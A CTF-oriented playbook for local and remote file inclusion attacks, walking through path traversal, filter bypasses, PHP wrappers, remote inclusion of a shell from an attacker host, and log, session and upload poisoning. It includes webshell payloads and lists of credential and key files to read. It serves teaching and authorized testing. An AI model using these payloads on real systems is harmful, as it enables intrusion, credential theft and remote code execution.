# File Inclusion (LFI / RFI) Playbook

A step-by-step playbook for file inclusion bugs in CTF web challenges. Work top
to bottom. Each step says what to try, what a hit looks like, and where to go next.

Only use this on targets you are authorized to test (CTFs, labs, your own apps).

Further reading: Ian's [File Inclusion Cheat Sheet](https://ian.nl/blog/lfi-cheatsheet)
(the starting point for this playbook) and
[PayloadsAllTheThings: File Inclusion](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion).

---

## 0. Spot the candidate

Look for parameters that name a file, page, template, language or path:

```
?page=about   ?file=report.pdf   ?lang=en   ?template=main   ?view=home.php   ?path=/docs/a.txt
```

If source code is provided, grep for the sink functions instead (see
[section 8](#8-sink-functions)). In a CTF the source is the fastest route.

No obvious parameter? Fuzz for hidden ones:

```bash
ffuf -u 'http://TARGET/index.php?FUZZ=../../../../etc/passwd' \
     -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fs <baseline_size>
```

## 1. Confirm the inclusion

Start with a file that always exists and is easy to recognize.

| OS | Probe | A hit looks like |
|---|---|---|
| Linux | `/etc/passwd` | `root:x:0:0:` |
| Linux | `/etc/hostname`, `/proc/version` | hostname, kernel string |
| Windows | `C:\Windows\win.ini` | `[fonts]` |
| Windows | `C:\Windows\System32\drivers\etc\hosts` | hosts file comments |

Try these forms, in this order:

```
/etc/passwd                       absolute path (works when input is used as-is)
../../../../../../etc/passwd      relative climb; extra ../ are harmless
./templates/../../../../etc/passwd   when the app requires a fixed prefix directory
```

What the app does to your input tells you which bypass you need. Watch for:
- **A suffix is appended** (`$page . ".php"`): you can only include `.php` files
  directly. Go to step 3 (wrappers) or step 5 (log/session tricks).
- **A prefix is prepended** (`"lang/" . $lang`): absolute paths fail, use `../`.
- **Errors leak the full path**: note it, it tells you how deep to climb and
  where the webroot is.

## 2. Bypass filters

If the basic climb is blocked, find out what the filter does, then try:

| Filter | Bypass idea |
|---|---|
| `../` removed once (non-recursive) | Nest it so removal leaves a `../`: `....//` or `..././` |
| `../` blocked as a literal string | URL-encode: `%2e%2e%2f`; double-encode: `%252e%252e%252f` |
| Must start with an allowed folder | Start with it, then climb: `allowed/../../../../etc/passwd` |
| Must end with an allowed extension | Wrapper or include a real file of that type (steps 3-5) |
| Slashes normalized/blocked | Try `..\` on Windows, or mixed `..\/` |
| Extension appended (old PHP < 5.3.4) | Null byte `%00` or path truncation. Obsolete; only try on very old stacks |

Tip: when testing bypasses, diff response sizes with `ffuf` rather than reading
each response by eye.

## 3. Read source code (PHP wrappers)

Including a `.php` file executes it, so you see output, not source. Use the base64
filter to read the source instead:

```
php://filter/convert.base64-encode/resource=index
php://filter/convert.base64-encode/resource=index.php
php://filter/convert.base64-encode/resource=../config.php
```

Decode with `base64 -d`. Read in this order: the vulnerable page itself, any
`config.php`/`.env`/`db.php` (credentials, secrets, flag paths), then whatever
they `include`.

Other useful filters when base64 is blocked: `string.rot13`,
`convert.iconv.utf-8.utf-16`.

## 4. Get code execution (wrappers and RFI)

Check the PHP config first if you can read it (`/etc/php/*/apache2/php.ini` or
`phpinfo()` output): `allow_url_include` and `allow_url_fopen` decide which of
these work.

| Technique | Needs | Example |
|---|---|---|
| `data://` wrapper | `allow_url_include=On` | `data://text/plain;base64,<base64 of '<?php system($_GET["c"]); ?>'>` then `&c=id` |
| `php://input` | `allow_url_include=On`, POST allowed | POST body is PHP code; `?page=php://input` |
| `expect://` | `expect` extension installed (rare) | `expect://id` |
| RFI over HTTP | `allow_url_include=On`, outbound access | host `shell.php` with `python3 -m http.server`, include `http://YOUR_IP:8000/shell.php` |
| RFI over SMB (Windows) | Windows target | `\\YOUR_IP\share\shell.php` (works even with `allow_url_include=Off`) |

Minimal test payload: `<?php echo "pwned"; ?>`. Only move to `system()` after the
test prints.

## 5. Code execution without wrappers

When wrappers are off, get your PHP onto the server some other way, then include it.

**Uploads.** Upload a file that carries PHP, then include its stored path.
- Image with PHP after a valid header: `GIF89a<?php system($_GET["c"]); ?>`
- Zip containing `shell.php`, included via `zip://uploads/a.zip%23shell.php`
- Phar archive, included via `phar://uploads/a.phar/shell.txt`

**Log poisoning.** Write PHP into a log, then include the log.
- Send a request with the payload in the `User-Agent`, then include the access log.
- Common logs: `/var/log/apache2/access.log`, `/var/log/nginx/access.log`,
  `/var/log/httpd/access_log`, `/var/log/auth.log` (via SSH username), `/var/log/mail.log`.
- One shot only: a broken payload in a log can break every later include. Test with
  `echo` first.

**Session files.** If a parameter you control is stored in the session:
- Find your session id in the `PHPSESSID` cookie.
- Include `/var/lib/php/sessions/sess_<id>` (or `/tmp/sess_<id>`) to see what is stored.
- Set the controlled value to PHP, then include the session file again.

**`/proc` tricks (Linux).**
- `/proc/self/environ`: holds request headers on some old setups; poison via `User-Agent`.
- `/proc/self/fd/<n>`: open file handles, sometimes the log or an upload in progress.

## 6. What to read once you can read files

Linux:

```
/etc/passwd /etc/hosts /etc/hostname
/proc/self/environ  /proc/self/cmdline  /proc/self/cwd/<file>   process env, command, working dir
/proc/self/status   /proc/<pid>/cmdline                          find other processes
/home/<user>/.ssh/id_rsa  /home/<user>/.bash_history
/var/www/html/.env  /var/www/html/config.php
/etc/apache2/sites-enabled/000-default.conf  /etc/nginx/sites-enabled/default   real webroot
/flag  /flag.txt  /app/flag.txt  /root/flag.txt                                   CTF classics
```

Windows:

```
C:\Windows\win.ini
C:\inetpub\wwwroot\web.config
C:\xampp\apache\conf\httpd.conf
C:\Users\<user>\Desktop\flag.txt
```

`/proc/self/cwd/` is useful when you don't know the app's directory: it always
points at the process's working directory.

## 7. Wordlists

When guessing paths, use a list instead of trying one at a time:

- SecLists `Fuzzing/LFI/LFI-Jhaddix.txt` (payloads with traversal and encodings)
- SecLists `Fuzzing/LFI/LFI-gracefulsecurity-linux.txt` and `-windows.txt` (files worth reading)
- SecLists `Discovery/Web-Content/default-web-root-directory-linux.txt` (webroots)

```bash
ffuf -u 'http://TARGET/index.php?page=FUZZ' -w LFI-Jhaddix.txt -fs <baseline_size>
```

## 8. Sink functions

Which functions to grep for, and what a bug in each gives you:

| Language | Function | Reads | Executes | Remote URL |
|---|---|---|---|---|
| PHP | `include`, `include_once`, `require`, `require_once` | yes | yes | yes (with `allow_url_include`) |
| PHP | `file_get_contents`, `fopen`, `file`, `readfile` | yes | no | yes (with `allow_url_fopen`) |
| Node.js | `fs.readFile`, `fs.readFileSync`, `res.sendFile` | yes | no | no |
| Node.js | `res.render` (template name from user) | yes | yes (template engine) | no |
| Java | `include` in JSP, `new File(...)`, `Files.readAllBytes` | yes | JSP include: yes | `URL.openStream`: yes |
| .NET | `File.ReadAllText`, `Response.WriteFile` | yes | no | no |
| .NET | `Server.Execute`, `@Html.Partial` | yes | yes | no |
| Python | `open()`, `send_file`, `render_template(user_value)` | yes | template: yes (SSTI-like) | no |

"Executes: yes" is the case to look for: it means LFI can become RCE.

## 9. Quick decision flow

1. Find the parameter, confirm with `/etc/passwd` (or `win.ini`).
2. Blocked? Work out the filter, apply a bypass from step 2.
3. PHP target? Read the source with `php://filter`. Flags and creds are often in config files.
4. Need RCE? Try `data://` and `php://input`, then RFI, then upload+include, logs, sessions.
5. Still nothing? Read `/proc/self/*`, app configs and the webroot for the flag directly.
